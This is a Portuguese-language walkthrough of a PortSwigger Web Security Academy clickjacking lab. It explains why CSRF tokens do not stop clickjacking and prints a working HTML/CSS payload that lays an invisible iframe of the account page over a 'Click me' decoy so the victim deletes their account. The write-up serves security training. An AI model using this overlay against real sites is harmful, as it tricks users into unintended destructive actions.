# Lab 01 — Basic Clickjacking with CSRF Token Protection

**Nível:** Apprentice
**URL:** https://portswigger.net/web-security/clickjacking/lab-basic-csrf-protected
**Categoria:** Clickjacking

## Objetivo

Enganar a vítima para clicar em "Delete account" sobreposto ao decoy "Click me". Credenciais: `wiener:peter`.

## Vulnerabilidade

A página `/my-account` contém um botão "Delete account" protegido por token CSRF. No entanto, o clickjacking não precisa forjar a requisição — usa o clique legítimo do usuário autenticado (com token CSRF válido) em sessão real. O token CSRF não protege contra clickjacking pois o clique ocorre na página legítima com a sessão ativa da vítima.

## Passos para resolver

1. Definir `opacity: 0.5` inicialmente para ver iframe sobreposto ao decoy
2. Ajustar valores de `top` e `left` até o botão "Delete account" do iframe coincidir com o texto "Click me"
3. Mudar opacity para `0.0001` antes de entregar à vítima
4. Hospedar no exploit server e "Deliver exploit to victim"

## Exploit / Payload

```html
<style>
  iframe {
    position: relative;
    width: 500px;
    height: 700px;
    opacity: 0.0001;   /* invisível (use 0.1 para calibrar posição) */
    z-index: 2;
  }
  div {
    position: absolute;
    top: 300px;        /* ajustar para alinhar com botão "Delete account" */
    left: 60px;
    z-index: 1;
    color: red;
    font-size: 20px;
  }
</style>
<div>Click me</div>
<iframe src="https://SEU-LAB-ID.web-security-academy.net/my-account"></iframe>
```

## Por que funciona

O clickjacking contorna proteções CSRF porque não forja uma requisição cross-site — captura um clique legítimo do próprio usuário na página real. O iframe invisível carrega `/my-account` com a sessão autenticada da vítima, incluindo o token CSRF válido já presente no formulário. O usuário vê apenas o decoy "Click me", mas na verdade clica no botão "Delete account" do iframe sobreposto. O navegador processa o clique como uma ação legítima do usuário na página autenticada, e o token CSRF passa na validação pois foi gerado para aquela sessão.
